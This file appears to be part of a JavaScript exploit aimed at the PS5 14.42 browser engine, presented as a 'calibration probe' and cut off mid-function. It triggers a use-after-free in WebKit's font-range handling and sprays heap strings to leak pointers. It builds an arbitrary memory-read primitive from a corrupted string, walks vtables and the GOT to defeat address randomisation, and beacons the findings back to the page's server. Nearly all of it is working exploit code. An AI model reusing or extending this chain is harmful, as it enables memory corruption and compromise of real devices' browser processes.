// PS5 14.42 fontRanges calibration probe.
//
// Derived from PR #415 payloads/14.20-full/src/webkit/fontranges-entry.js
// (CSSSegmentedFontFace::fontRanges() reentrancy UAF) and its first two
// stages (leak + corrupted StringImpl read oracle). It does NOT run the
// 14.20 native chain and does NOT assume any 14.42 WebKit RVA.
//
// Anchor: the Stage-2 vtable pointer VT (CSSFontAccessor vtable) is used as
// a version-independent anchor. Every candidate offset is reported as a
// delta from VT, so no ELF-base scan and no crash-prone below-base read is
// needed. All candidate values still need console confirmation.
//
// Beacons to send back:
//   MEASURE-FA, MEASURE-VT, MEASURE-ANCHOR
//   MEASURE-ACTIVE-FA5, MEASURE-CF, MEASURE-CLIENT-TABLE, MEASURE-CLIENT-*
//   MEASURE-CLIENT-PICK, MEASURE-OBSERVER*, MEASURE-WRAPPER*, MEASURE-REAL-K-*
//   MEASURE-FUNCTION-AP, MEASURE-FUNCTION-VTABLE
//   MEASURE-CLIENT-VTABLE, MEASURE-FAKE-CLIENT-VTABLE, MEASURE-RELATIONS
//   MEASURE-GOT-WIN, MEASURE-GOT-CL-*, MEASURE-GOT-EXT-*
//   MEASURE-GOT-Q-*, MEASURE-GOT-BASE, MEASURE-GOT-DUMP-*, MEASURE-GOT-PAIR*
//   MEASURE-TEXT-SKIP
//   MEASURE-DONE or MEASURE-ABORT

//#region constants
const FR_MAX_CYCLES = 256;
const PAGE_SIZE = 0x1000;
// The Stage-2 corrupted string has m_length ~0x10FFFF, so one P45 redirect
// can read at most 0x100000 bytes safely.
const TEXT_SCAN_CHUNK = 0x100000;
// Text window constants are kept only for the disabled text scanner.
const SLOT4_WIN_BACK = 0x0;
const SLOT4_WIN_FWD = 0x400000;
const TAIL_WIN_START = 0x740000;
const TAIL_WIN_END = 0x6c1000;
// GOT window: VT + 0x100000 .. VT + 0x200000 (1 MiB). 14.20 GOT is at
// VT + 0x1cf000; the chain reads up to +0x4fd0 from there. The next 1 MiB
// window (+0x200000) crashed the WebProcess on 14.42, so stay in this one.
const GOT_WIN_BACK = 0x100000;
const GOT_WIN_LEN = 0x100000;
// 14.42 GOT base candidate delta from VT (14.20 = 0x1cf000). The measured
// 31-entry libkernel cluster sits at slots 0x1d2930..0x1d2a38. With this
// base that is GOT+0x2930..0x2a38, around the 14.20 errno (0x2950) and
// strerror (0x2970) slots. Not yet verified against the ELF symbol table.
const GOT_BASE_DELTA = 0x1d0000;
const GOT_DUMP_END = 0x1d6000;
const GOT_QWORDS = [
  ['s12', 0x60], ['s14', 0x70], ['s16', 0x80], ['s20', 0xa0],
  ['s336', 0xa80], ['s392', 0xc40],
  ['lj', 0x2828], ['errno', 0x2950], ['strerror', 0x2970],
  ['sj', 0x3e38], ['req', 0x46f8], ['memcpy', 0x4fd0],
];
const LIB_LO = 0x800000000;
const LIB_HI = 0x900000000;
// Module-like value filter for GOT classification (margin around VT).
const MODULE_LO_BACK = 0x7a00000;
const MODULE_HI_FWD = 0x1400000;
const RUN_ID = 'f1442-' + Date.now().toString(36) + '-' + Math.floor(Math.random() * 0x7fffffff).toString(36);
//#endregion

//#region state
const fr_ctx = [];
const fr_keep = [];
const fr_spray = [];
const fr_plan = [];
const fr_cache = new Map();
const font_sets = [];

let fr_stage = 0;
let fr_in_getter = false;
let fr_hit_string = -1;
let fr_s_alloc_lo = 0;
let fr_s_alloc_hi = 0;
let fr_leaked_lo = 0;
let fr_leaked_hi = 0;
let fr_vt_lo = 0;
let fr_vt_hi = 0;
let fr_corrupted = null;

let fr_cf = 0;
let fr_fake_client_vt = 0;
let fr_function_ap = 0;
let fr_client_ap = 0;
let fr_client_slot4 = 0;
let fr_real_selector = null;

let terminal = false;
let last_verdict_ok = false;
let beacon_seq = 0;
//#endregion

//#region beacon/ui
function uiLine(text) {
  const el = document.getElementById('console');
  if (el) {
    el.append(text + '\n');
    el.scrollTop = el.scrollHeight;
  }
}

function beacon(tag, data) {
  let body = String(data);
  if (body.length > 1800) body = body.slice(0, 1800) + '...';
  try {
    const url = `/beacon/${encodeURIComponent(tag)}?rid=${encodeURIComponent(RUN_ID)}&seq=${++beacon_seq}&ts=${Date.now()}`;
    navigator.sendBeacon(url, body);
  } catch (ignore) {}
}

function fr_log(tag, data) {
  beacon(tag, data);
  uiLine('[' + tag + '] ' + String(data));
}

function verdict(value, ok) {
  if (terminal) return;
  terminal = true;
  last_verdict_ok = !!ok;
  fr_log('VERDICT', value);
  const el = document.getElementById('verdict');
  if (el) {
    el.textContent = value;
    el.style.background = ok ? '#d6f5cf' : '#f7d4d4';
    el.style.color = ok ? '#174a10' : '#5a1010';
  }
}

function fr_abort(reason) {
  try {
    delete FontFace.prototype.then;
  } catch (ignore) {}
  fr_log('MEASURE-ABORT', reason);
  verdict('MEASURE_FAIL ' + reason, false);
}
//#endregion

//#region numeric helpers
function hex32(x) {
  return ('00000000' + (x >>> 0).toString(16)).slice(-8);
}

function hex64(x) {
  const n = Number(x);
  const hi = Math.floor(n / 4294967296);
  const lo = n >>> 0;
  return '0x' + hex32(hi) + hex32(lo);
}

function fr_hex8(v) {
  return hex32(v);
}

function fr_ptr_text(lo, hi) {
  return '0x' + hex32(hi) + hex32(lo);
}

function fr_ptr(lo, hi) {
  return hi * 4294967296 + lo;
}

function fr_parts(x) {
  return { lo: x >>> 0, hi: Math.floor(x / 4294967296) >>> 0 };
}

function fr_add_off(lo, hi, off) {
  const n = lo + off;
  const r = { lo: n >>> 0, hi: hi };
  if (n > 0xffffffff) r.hi++;
  if (n < 0) r.hi--;
  r.hi >>>= 0;
  return r;
}

function fr_u32(s, o) {
  return (s.charCodeAt(o) | (s.charCodeAt(o + 1) << 8) | (s.charCodeAt(o + 2) << 16) | (s.charCodeAt(o + 3) << 24)) >>> 0;
}

function fr_set32(a, o, v) {
  a[o] = v & 255;
  a[o + 1] = (v >>> 8) & 255;
  a[o + 2] = (v >>> 16) & 255;
  a[o + 3] = (v >>> 24) & 255;
}

function rd_u32(a, o) {
  return (a[o] | (a[o + 1] << 8) | (a[o + 2] << 16) | (a[o + 3] << 24)) >>> 0;
}

function rd_u64(a, o) {
  return rd_u32(a, o) + rd_u32(a, o + 4) * 4294967296;
}

function offhex(x) {
  return x < 0 ? '-0x' + (-x).toString(16) : '0x' + x.toString(16);
}

function fr_vt_num() {
  return fr_ptr(fr_vt_lo, fr_vt_hi);
}

function fr_is_heap(lo, hi) {
  return hi === fr_leaked_hi && lo !== 0;
}

function fr_num_heap(x) {
  const p = fr_parts(x);
  return fr_is_heap(p.lo, p.hi);
}

function fr_is_lib_ptr(x) {
  return x >= LIB_LO && x < LIB_HI;
}

function fr_is_module_like(x) {
  const vt = fr_vt_num();
  return x >= vt - MODULE_LO_BACK && x < vt + MODULE_HI_FWD;
}

function fr_compute_to(from) {
  const b = from & ~7;
  let to = b | 4;
  if (to < from) to += 8;
  return to;
}

function fr_pointer_data(lo, hi, off) {
  return [
    { from: lo & 0xffff, to: 0x10ffff, off: off },
    { from: (lo >>> 16) & 0xffff, to: 0x10ffff, off: off + 2 },
    { from: hi & 0x1fffff, to: fr_compute_to(hi & 0x1fffff), off: off + 4 },
  ];
}
//#endregion

//#region fontRanges UAF primitives
function fr_inner_sizes(family, arr, tag, chr) {
  for (let i = 0; i < 5; i++) {
    const c = document.createElement('canvas');
    c.width = c.height = 10;
    arr.push(c);
    const ic = c.getContext('2d');
    ic.font = 11 + i + 'px ' + family;
    ic.measureText(chr);
  }
}

function fr_make_forge_spray(target_lo, target_hi, count, arr) {
  const codes = [];
  for (let z = 0; z < 824; z++) codes[z] = 0;
  for (let b = 0; b < 8; b++) {
    const off = 68 + 104 * b;
    fr_set32(codes, off, target_lo);
    fr_set32(codes, off + 4, target_hi);
    fr_set32(codes, off + 8, 1);
    fr_set32(codes, off + 12, 0);
  }
  for (let j = 0; j < count; j++) arr.push(String.fromCharCode.apply(null, codes));
}

function fr_sync_cycle(d) {
  if (fr_stage + 1 > FR_MAX_CYCLES) throw new Error('FR_CYCLE_LIMIT');
  fr_stage++;
  const s = fr_stage;
  fr_plan[s] = d;
  const ur = 'U+' + d.from.toString(16).toUpperCase() + '-' + d.to.toString(16).toUpperCase();
  const face = new FontFace('FR' + s, 'local(serif)', { unicodeRange: ur });
  face.loaded;
  document.fonts.add(face);
  try {
    fr_ctx[s - 1].font = '10px FR' + s;
    fr_ctx[s - 1].measureText(String.fromCharCode(d.from));
  } catch (e) {
    fr_log('S' + s + '-X', e.name);
  }
  return s;
}

function fr_sync_redirect_parts(lo, hi, label) {
  const ds = fr_pointer_data(lo, hi, 8);
  for (let i = 0; i < 3; i++) {
    const a = fr_add_off(fr_s_alloc_lo, fr_s_alloc_hi, ds[i].off);
    fr_sync_cycle({ from: ds[i].from, to: ds[i].to, targetLo: a.lo, targetHi: a.hi, label: label + '-R' + i });
  }
}

function fr_sync_redirect(address, label) {
  const p = fr_parts(address);
  fr_sync_redirect_parts(p.lo, p.hi, label);
}

function fr_yield(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

async function fr_async_redirect(address, label) {
  fr_sync_redirect(address, label);
  await fr_yield(80);
}

function fr_read_memory(address, length, label) {
  const addr = Number(address);
  const size = Number(length);
  if (addr <= 0) throw new RangeError('invalid read address');
  if (size <= 0 || size > 0x10000) throw new RangeError('invalid read length: ' + length);

  const out = [];
  let done = 0;
  while (done < size) {
    const current = addr + done;
    const page = Math.floor(current / PAGE_SIZE) * PAGE_SIZE;
    const offset = current - page;
    const take = Math.min(size - done, PAGE_SIZE - offset);
    let bytes = fr_cache.get(page);
    if (!bytes) {
      fr_sync_redirect(page, 'READ_' + label);
      bytes = new Array(PAGE_SIZE);
      for (let i = 0; i < PAGE_SIZE; i++) bytes[i] = fr_corrupted.charCodeAt(i) & 255;
      if (fr_cache.size >= 24) fr_cache.clear();
      fr_cache.set(page, bytes);
    }
    for (let i = 0; i < take; i++) out.push(bytes[offset + i]);
    done += take;
  }
  return out;
}

function fr_read_contiguous(address, length) {
  const addr = Number(address);
  if (addr <= 0) throw new RangeError('invalid read address');
  if (length <= 0 || length > 0x110000) throw new RangeError('invalid contiguous read length');
  fr_sync_redirect(addr, 'CONTIG');
  const out = new Array(length);
  for (let i = 0; i < length; i++) out[i] = fr_corrupted.charCodeAt(i) & 255;
  return out;
}

function fr_read_qword(address, label) {
  const b = fr_read_memory(address, 8, label || 'QWORD');
  return rd_u64(b, 0);
}
//#endregion

//#region stage 1/2
function fr_init_stage_one() {
  fr_stage = 1;
  const face1 = new FontFace('FR1', 'local(serif)');
  face1.loaded;
  document.fonts.add(face1);
  try {
    fr_ctx[0].font = '10px FR1';
    fr_ctx[0].measureText('a');
  } catch (e) {
    fr_log('S1-X', e.name);
  }
  setTimeout(function () {
    let cand = 0;
    for (let i = 0; i < fr_spray[0].length; i++) {
      for (let b = 0; b < 8; b++) {
        const off = 68 + 104 * b;
        const lo = fr_u32(fr_spray[0][i], off);
        const hi = fr_u32(fr_spray[0][i], off + 4);
        const cap = fr_u32(fr_spray[0][i], off + 8);
        const sz = fr_u32(fr_spray[0][i], off + 12);
        if ((lo || hi) && sz > 0 && cap === 1) {
          cand++;
          if (cand === 1) {
            fr_leaked_lo = lo;
            fr_leaked_hi = hi;
            fr_hit_string = i;
            const ioff = 104 * (b + 1);
            fr_s_alloc_lo = (lo - ioff) >>> 0;
            fr_s_alloc_hi = hi;
            if (lo < ioff) fr_s_alloc_hi--;
          }
        }
      }
    }
    if (!cand) {
      fr_abort('stage1-no-leak');
      return;
    }
    fr_log('MEASURE-FA', fr_ptr_text(fr_leaked_lo, fr_leaked_hi) + '|strings=' + fr_spray[0].length + '|hitIdx=' + fr_hit_string + '|cand=' + cand);
    fr_init_stage_two();
  }, 100);
}

function fr_init_stage_two() {
  fr_stage = 2;
  const face2 = new FontFace('FR2', 'local(serif)', { unicodeRange: 'U+2-10FFFF' });
  face2.loaded;
  document.fonts.add(face2);
  try {
    fr_ctx[1].font = '10px FR2';
    fr_ctx[1].measureText('a');
  } catch (e) {
    fr_log('S2-X', e.name);
  }
  setTimeout(function () {
    fr_corrupted = fr_spray[0][fr_hit_string];
    if (fr_corrupted.length <= 824) {
      fr_abort('stage2-no-OOB|len=' + fr_corrupted.length);
      return;
    }
    fr_vt_lo = fr_u32(fr_corrupted, 0);
    fr_vt_hi = fr_u32(fr_corrupted, 4);
    const vt = fr_ptr(fr_vt_lo, fr_vt_hi);
    fr_log('MEASURE-VT', fr_ptr_text(fr_vt_lo, fr_vt_hi) + '|oobLen=' + fr_corrupted.length + '|cycles=' + fr_stage);
    if (!fr_is_lib_ptr(vt)) {
      fr_log('MEASURE-VT-WARN', 'vt not in 0x800000000..0x900000000 range');
    }
    fr_log('MEASURE-ANCHOR', 'vt=' + hex64(vt) + '|note=all offsets below are deltas from VT');
    // P45 write of 0xdead1337 at FA; same 3-cycle activation as the 14.20 entry.
    const ds = fr_pointer_data(0xdead1337, 0, 0);
    for (let i = 0; i < 3; i++) {
      const a = fr_add_off(fr_leaked_lo, fr_leaked_hi, ds[i].off);
      fr_plan[fr_stage + 1 + i] = { from: ds[i].from, to: ds[i].to, targetLo: a.lo, targetHi: a.hi, label: 'FA-ACT-P' + i };
    }
    fr_read_chain();
  }, 100);
}
//#endregion

//#region chain walk (measurement-only, no RVA gates)
async function fr_read_chain() {
  try {
    const planStart = fr_stage + 1;
    for (let i = 0; i < 3; i++) fr_sync_cycle(fr_plan[planStart + i]);
    await fr_async_redirect(fr_ptr(fr_leaked_lo, fr_leaked_hi), 'FA');

    const al = fr_u32(fr_corrupted, 12);
    const ah = fr_u32(fr_corrupted, 16);
    fr_log('MEASURE-ACTIVE-FA5', fr_ptr_text(al, ah));
    if (!fr_is_heap(al, ah) || al === fr_leaked_lo) {
      fr_abort('invalid-active-fa5');
      return;
    }
    await fr_async_redirect(fr_ptr(al, ah), 'ACTIVE');

    const cl = fr_u32(fr_corrupted, 32);
    const ch = fr_u32(fr_corrupted, 36);
    fr_log('MEASURE-CF', fr_ptr_text(cl, ch));
    if (!fr_is_heap(cl, ch)) {
      fr_abort('invalid-cf');
      return;
    }
    fr_cf = fr_ptr(cl, ch);
    await fr_async_redirect(fr_cf, 'CF');

    const tl = fr_u32(fr_corrupted, 0x58);
    const th = fr_u32(fr_corrupted, 0x5c);
    fr_log('MEASURE-CLIENT-TABLE', fr_ptr_text(tl, th));
    if (!fr_is_heap(tl, th)) {
      fr_abort('invalid-client-table');
      return;
    }
    await fr_async_redirect(fr_ptr(tl, th), 'CLIENT-TABLE');

    const buckets = [];
    for (let bi = 0; bi < 8; bi++) {
      const blo = fr_u32(fr_corrupted, bi * 8);
      const bhi = fr_u32(fr_corrupted, bi * 8 + 4);
      if (fr_is_heap(blo, bhi)) buckets.push({ lo: blo, hi: bhi });
    }
    fr_log('MEASURE-BUCKET-COUNT', String(buckets.length));
    if (!buckets.length) {
      fr_abort('no-client-bucket');
      return;
    }

    const vt = fr_vt_num();
    const clients = [];
    for (let bi = 0; bi < buckets.length && bi < 4; bi++) {
      await fr_async_redirect(fr_ptr(buckets[bi].lo, buckets[bi].hi), 'BUCKET-' + bi);
      const clo = fr_u32(fr_corrupted, 8);
      const chi = fr_u32(fr_corrupted, 12);
      if (!fr_is_heap(clo, chi)) {
        fr_log('MEASURE-CLIENT-' + bi, 'empty');
        continue;
      }
      await fr_async_redirect(fr_ptr(clo, chi), 'CLIENT-' + bi);
      const vpl = fr_u32(fr_corrupted, 0);
      const vph = fr_u32(fr_corrupted, 4);
      const otl = fr_u32(fr_corrupted, 0x58);
      const oth = fr_u32(fr_corrupted, 0x5c);
      const vtAbs = fr_ptr(vpl, vph);
      const libLike = fr_is_lib_ptr(vtAbs);
      const vtDelta = vtAbs - vt;
      let tableOk = 0;
      let keyCount = 0;
      let tableSize = 0;
      let tableFirst = '';
      let tableEntries = 0;
      if (libLike && fr_is_heap(otl, oth)) {
        const otAbs = fr_ptr(otl, oth);
        const hdr = fr_read_memory(otAbs - 16, 16, 'OBS-HDR-' + bi);
        const deletedCount = rd_u32(hdr, 0);
        keyCount = rd_u32(hdr, 4);
        const tableSizeMask = rd_u32(hdr, 8);
        tableSize = rd_u32(hdr, 12);
        const hdrOk =
          deletedCount <= 256 &&
          keyCount >= 1 &&
          keyCount <= 8 &&
          tableSize >= 2 &&
          tableSize <= 256 &&
          (tableSize & (tableSize - 1)) === 0 &&
          tableSizeMask === tableSize - 1;
        if (hdrOk) {
          const ent = fr_read_memory(otAbs, 64, 'OBS-BUCKET0-' + bi);
          let firstHeap = 0;
          for (let ei = 0; ei < 8; ei++) {
            const ev = rd_u64(ent, ei * 8);
            const ep = fr_parts(ev);
            if (fr_is_heap(ep.lo, ep.hi)) {
              tableEntries++;
              if (!firstHeap) firstHeap = ev;
            }
          }
          tableFirst = firstHeap ? hex64(firstHeap) + ':heap' : 'none';
          if (tableEntries >= 1) tableOk = 1;
        }
      }
      fr_log(
        'MEASURE-CLIENT-' + bi,
        'ptr=' + fr_ptr_text(clo, chi) +
          '|vtable=' + fr_ptr_text(vpl, vph) +
          '|vtDelta=' + offhex(vtDelta) +
          '|libLike=' + (libLike ? 1 : 0) +
          '|obsTable=' + fr_ptr_text(otl, oth) +
          '|keys=' + keyCount +
          '|size=' + tableSize +
          '|ent=' + tableEntries +
          '|tableOk=' + tableOk +
          '|first=' + tableFirst,
      );
      clients.push({ client: fr_ptr(clo, chi), vtable: vtAbs, libLike: libLike, delta: vtDelta, otl: otl, oth: oth, tableOk: tableOk });
    }

    let picked = null;
    for (let i = 0; i < clients.length; i++) {
      if (clients[i].libLike && clients[i].tableOk) {
        picked = clients[i];
        break;
      }
    }
    if (!picked) {
      for (let i = 0; i < clients.length; i++) {
        if (clients[i].libLike) {
          picked = clients[i];
          break;
        }
      }
    }
    if (!picked) {
      fr_log('MEASURE-CLIENT-PICK', 'none|clients=' + clients.length);
      fr_abort('no-lib-client-vtable');
      return;
    }
    fr_fake_client_vt = picked.vtable;
    fr_log('MEASURE-CLIENT-PICK', 'vtable=' + hex64(fr_fake_client_vt) + '|delta=' + offhex(picked.delta) + '|tableOk=' + picked.tableOk + '|cycles=' + fr_stage);

    await fr_async_redirect(fr_ptr(picked.otl, picked.oth), 'OBSERVER-TABLE');
    let il = 0;
    let ih = 0;
    for (let ob = 0; ob < 8; ob++) {
      const plo = fr_u32(fr_corrupted, ob * 8);
      const phi = fr_u32(fr_corrupted, ob * 8 + 4);
      if (fr_is_heap(plo, phi)) {
        il = plo;
        ih = phi;
        break;
      }
    }
    fr_log('MEASURE-OBSERVER-WEAKPTR', fr_ptr_text(il, ih));
    if (!il) {
      fr_abort('no-observer-weakptr');
      return;
    }
    const obsImpl = fr_ptr(il, ih);
    await fr_async_redirect(obsImpl, 'OBSERVER-IMPL');

    const ol = fr_u32(fr_corrupted, 8);
    const oh = fr_u32(fr_corrupted, 12);
    fr_log('MEASURE-OBSERVER', fr_ptr_text(ol, oh));
    if (!fr_is_heap(ol, oh) || ol === il) {
      fr_abort('invalid-observer');
      return;
    }
    const observer = fr_ptr(ol, oh);
    await fr_async_redirect(observer, 'OBSERVER');

    const wl = fr_u32(fr_corrupted, 8);
    const wh = fr_u32(fr_corrupted, 12);
    const bl = fr_u32(fr_corrupted, 0);
    const bh = fr_u32(fr_corrupted, 4);
    const backOk = bl === il && (bh & 0xffff) === (ih & 0xffff);
    fr_log('MEASURE-WRAPPER', fr_ptr_text(wl, wh) + '|backptr=' + fr_ptr_text(bl, bh) + '|backOk=' + (backOk ? 1 : 0));
    if (!fr_is_heap(wl, wh) || wl === ol || !backOk) {
      fr_abort('invalid-callable-wrapper');
      return;
    }
    await fr_async_redirect(fr_ptr(wl, wh), 'ORIG-WRAPPER');

    for (let q = 0; q < 4; q++) {
      fr_log('MEASURE-REAL-K-0x' + (q * 8).toString(16), fr_ptr_text(fr_u32(fr_corrupted, q * 8), fr_u32(fr_corrupted, q * 8 + 4)));
    }
    const rsLo = fr_u32(fr_corrupted, 8);
    const rsHi = fr_u32(fr_corrupted, 12);
    fr_real_selector = { lo: rsLo, hi: rsHi };
    const fvtLo = fr_u32(fr_corrupted, 0);
    const fvtHi = fr_u32(fr_corrupted, 4);
    const fvt = fr_ptr(fvtLo, fvtHi);
    fr_function_ap = fvt;
    fr_log(
      'MEASURE-FUNCTION-AP',
      'vt=' + hex64(fvt) +
        '|delta=' + offhex(fvt - vt) +
        '|libLike=' + (fr_is_lib_ptr(fvt) ? 1 : 0) +
        '|realSelector=' + fr_ptr_text(rsLo, rsHi) +
        '|cycles=' + fr_stage,
    );
    await fr_finish_init();
  } catch (e) {
    fr_abort('READ_CHAIN_' + String((e && e.message) || e).slice(0, 120));
  }
}

async function fr_finish_init() {
  try {
    const vt = fr_vt_num();
    fr_log('MEASURE-HANDOFF-BEGIN', 'cf=' + hex64(fr_cf) + '|vt=' + hex64(vt));
    const wrapperImpl = fr_read_qword(fr_cf + 0x68, 'WRAPPER_IMPL');
    fr_log('MEASURE-WRAPPER-IMPL', hex64(wrapperImpl));
    if (!fr_num_heap(wrapperImpl)) {
      fr_abort('wrapper-impl-bad');
      return;
    }
    const weakFace = fr_read_qword(wrapperImpl + 8, 'WEAK_FACE');
    fr_log('MEASURE-WEAK-FACE', hex64(weakFace));
    if (!fr_num_heap(weakFace)) {
      fr_abort('weak-face-bad');
      return;
    }
    fr_client_ap = fr_read_qword(weakFace, 'WRAPPER_VT');
    const backing = fr_read_qword(weakFace + 0x10, 'WRAPPER_BACKING');
    const promise = fr_read_qword(weakFace + 0x18, 'WRAPPER_PROMISE');
    const apLib = fr_is_lib_ptr(fr_client_ap);
    fr_log(
      'MEASURE-WRAPPER',
      'weakFace=' + hex64(weakFace) +
        '|clientAP=' + hex64(fr_client_ap) +
        '|clientAPDelta=' + offhex(fr_client_ap - vt) +
        '|clientAPLibLike=' + (apLib ? 1 : 0) +
        '|backing=' + hex64(backing) +
        '|promise=' + hex64(promise) +
        '|backingIsCf=' + (backing === fr_cf ? 1 : 0),
    );
    if (backing !== fr_cf) {
      fr_abort('wrapper-bad-backing');
      return;
    }
    if (apLib) {
      const cv = fr_read_memory(fr_client_ap, 0x40, 'CLIENT-VTABLE');
      const slots = [];
      for (let i = 0; i < 8; i++) {
        const v = rd_u64(cv, i * 8);
        if (i === 4) fr_client_slot4 = v;
        slots.push('s' + i + '=' + offhex(v - vt));
      }
      fr_log('MEASURE-CLIENT-VTABLE', slots.join('|'));
    }
    if (fr_fake_client_vt) {
      const fv = fr_read_memory(fr_fake_client_vt, 0x40, 'FAKE-CLIENT-VTABLE');
      const slots = [];
      for (let i = 0; i < 8; i++) {
        const v = rd_u64(fv, i * 8);
        slots.push('s' + i + '=' + offhex(v - vt));
      }
      fr_log('MEASURE-FAKE-CLIENT-VTABLE', slots.join('|'));
    }
    if (fr_function_ap) {
      const ov = fr_read_memory(fr_function_ap, 0x30, 'FUNCTION-VTABLE');
      const slots = [];
      for (let i = 0; i < 6; i++) {
        const v = rd_u64(ov, i * 8);
        slots.push('s' + i + '=' + offhex(v - vt));
      }
      fr_log('MEASURE-FUNCTION-VTABLE', slots.join('|'));
      // 14.20 has the callable table (wk_function_ap) 0x8180 below this
      // observer wrapper vtable. Dump 0x100 bytes around that candidate.
      const ft = fr_function_ap - 0x8180;
      const tb = fr_read_memory(ft - 0x80, 0x100, 'FUNCTION-TABLE-CAND');
      const ftEntries = [];
      for (let off = 0; off + 8 <= 0x100; off += 8) {
        const v = rd_u64(tb, off);
        if (v === 0) continue;
        ftEntries.push('0x' + (off - 0x80).toString(16) + ':' + offhex(v - vt));
      }
      fr_log('MEASURE-FUNCTION-TABLE-CAND', 'candDelta=' + offhex(ft - vt) + '|' + ftEntries.join(','));
    }
    const apDelta = fr_client_ap && fr_fake_client_vt ? fr_client_ap - fr_fake_client_vt : 0;
    fr_log(
      'MEASURE-RELATIONS',
      'clientAP-fakeVt=' + offhex(apDelta) +
        '|clientAPDelta=' + offhex(fr_client_ap - vt) +
        '|fakeClientVtDelta=' + offhex(fr_fake_client_vt - vt) +
        '|functionApDelta=' + offhex(fr_function_ap - vt) +
        '|clientSlot4Delta=' + offhex(fr_client_slot4 - vt) +
        '|cycles=' + fr_stage,
    );

    fr_scan_got();
    fr_log('MEASURE-TEXT-SKIP', 'code-pages-execute-only|text scan disabled|cycles=' + fr_stage);
    fr_log('MEASURE-DONE', 'vt=' + hex64(vt) + '|cycles=' + fr_stage + '/' + FR_MAX_CYCLES + '|beacons=' + beacon_seq);
    verdict('MEASURE_OK cycles=' + fr_stage, true);
  } catch (e) {
    fr_abort('FINISH_' + String((e && e.message) || e).slice(0, 140));
  }
}
//#endregion

//#region GOT scan (VT-relative window)
function fr_scan_got() {
  const vt = fr_vt_num();
  const winStart = vt + GOT_WIN_BACK;
  const chunk = Math.min(TEXT_SCAN_CHUNK, Number(fr_corrupted.length) || TEXT_SCAN_CHUNK);
  const chunks = Math.ceil(GOT_WIN_LEN / chunk);
  const ext = [];
  const wantMap = new Map();
  const gotQ = {};
  for (let k = 0; k < GOT_QWORDS.length; k++) {
    wantMap.set(GOT_BASE_DELTA + GOT_QWORDS[k][1], GOT_QWORDS[k][0]);
  }
  let moduleCount = 0;
  let nonzero = 0;
  let total = 0;
  let bestCluster = null;
  for (let ci = 0; ci < chunks; ci++) {
    const off = ci * chunk;
    const len = Math.min(chunk, GOT_WIN_LEN - off);
    if (fr_stage + 3 + 4 > FR_MAX_CYCLES) {
      fr_log('MEASURE-GOT-SKIP', 'cycleBudget|stage=' + fr_stage + '|idx=' + ci + '/' + chunks + '|max=' + FR_MAX_CYCLES);
      break;
    }
    fr_sync_redirect(winStart + off, 'GOT-WIN-' + ci);
    for (let j = 0; j + 8 <= len; j += 8) {
      const v =
        (fr_corrupted.charCodeAt(j) & 255) |
        ((fr_corrupted.charCodeAt(j + 1) & 255) << 8) |
        ((fr_corrupted.charCodeAt(j + 2) & 255) << 16) |
        ((fr_corrupted.charCodeAt(j + 3) & 255) << 24);
      const hi =
        (fr_corrupted.charCodeAt(j + 4) & 255) |
        ((fr_corrupted.charCodeAt(j + 5) & 255) << 8) |
        ((fr_corrupted.charCodeAt(j + 6) & 255) << 16) |
        ((fr_corrupted.charCodeAt(j + 7) & 255) << 24);
      const value = (hi >>> 0) * 4294967296 + (v >>> 0);
      const wantName = wantMap.get(GOT_WIN_BACK + off + j);
      if (wantName) gotQ[wantName] = value;
      if (value === 0) continue;
      nonzero++;
      if (fr_is_module_like(value)) {
        moduleCount++;
        continue;
      }
      if (fr_is_lib_ptr(value)) {
        ext.push({ slot: GOT_WIN_BACK + off + j, value: value });
      }
    }
    fr_log(
      'MEASURE-GOT-CHUNK',
      'idx=' + ci + '/' + chunks +
        '|slotDelta=0x' + (GOT_WIN_BACK + off).toString(16) +
        '|len=0x' + len.toString(16) +
        '|cycles=' + fr_stage,
    );
  }
  total = ext.length;
  fr_log(
    'MEASURE-GOT-WIN',
    'vt=' + hex64(vt) +
      '|winDelta=0x' + GOT_WIN_BACK.toString(16) +
      '|len=0x' + GOT_WIN_LEN.toString(16) +
      '|chunk=0x' + chunk.toString(16) +
      '|chunks=' + chunks +
      '|nonzero=' + nonzero +
      '|moduleLike=' + moduleCount +
      '|ext=' + total +
      '|cycles=' + fr_stage,
  );
  const sorted = ext.slice().sort((a, b) => a.value - b.value);
  const clusters = [];
  let cur = null;
  for (let i = 0; i < sorted.length; i++) {
    const e = sorted[i];
    if (!cur || e.value - cur.max > 0x40000) {
      cur = { entries: [], min: e.value, max: e.value };
      clusters.push(cur);
    }
    cur.entries.push(e);
    if (e.value > cur.max) cur.max = e.value;
  }
  for (let i = 0; i < clusters.length && i < 12; i++) {
    const c = clusters[i];
    const first = c.entries[0];
    const last = c.entries[c.entries.length - 1];
    fr_log(
      'MEASURE-GOT-CL-' + i,
      'n=' + c.entries.length +
        '|span=0x' + (c.max - c.min).toString(16) +
        '|min=' + hex64(c.min) +
        '|max=' + hex64(c.max) +
        '|slotMinDelta=0x' + first.slot.toString(16) +
        '|slotMaxDelta=0x' + last.slot.toString(16),
    );
    if (!bestCluster || Math.abs(c.entries.length - 31) < Math.abs(bestCluster.entries.length - 31)) bestCluster = c;
  }
  // Dump external entries (slot delta from VT @ absolute pointer) for
  // offline setjmp/longjmp/libkernel-cluster identification.
  for (let i = 0; i < ext.length && i < 256; i += 8) {
    fr_log(
      'MEASURE-GOT-EXT-' + i,
      ext
        .slice(i, i + 8)
        .map((e) => '0x' + e.slot.toString(16) + '@' + hex64(e.value))
        .join(','),
    );
  }
  if (bestCluster) {
    fr_log(
      'MEASURE-GOT-BEST',
      'n=' + bestCluster.entries.length +
        '|span=0x' + (bestCluster.max - bestCluster.min).toString(16) +
        '|first=' + hex64(bestCluster.entries[0].value) +
        '|firstSlotDelta=0x' + bestCluster.entries[0].slot.toString(16) +
        '|last=' + hex64(bestCluster.entries[bestCluster.entries.length - 1].value),
    );
    for (let i = 0; i < bestCluster.entries.length && i < 36; i += 6) {
      fr_log(
        'MEASURE-LK-CL-' + (i / 6),
        bestCluster.entries
          .slice(i, i + 6)
          .map((e) => '0x' + e.slot.toString(16) + '@' + hex64(e.value))
          .join(','),
      );
    }
  }
  const q = (name) => hex64(gotQ[name] || 0);
  const qoff = (off) => '0x' + (GOT_BASE_DELTA + off).toString(16);
  fr_log('MEASURE-GOT-Q-LOW', 's12=' + qoff(0x60) + '@' + q('s12') + '|s14=' + qoff(0x70) + '@' + q('s14') + '|s16=' + qoff(0x80) + '@' + q('s16') + '|s20=' + qoff(0xa0) + '@' + q('s20'));
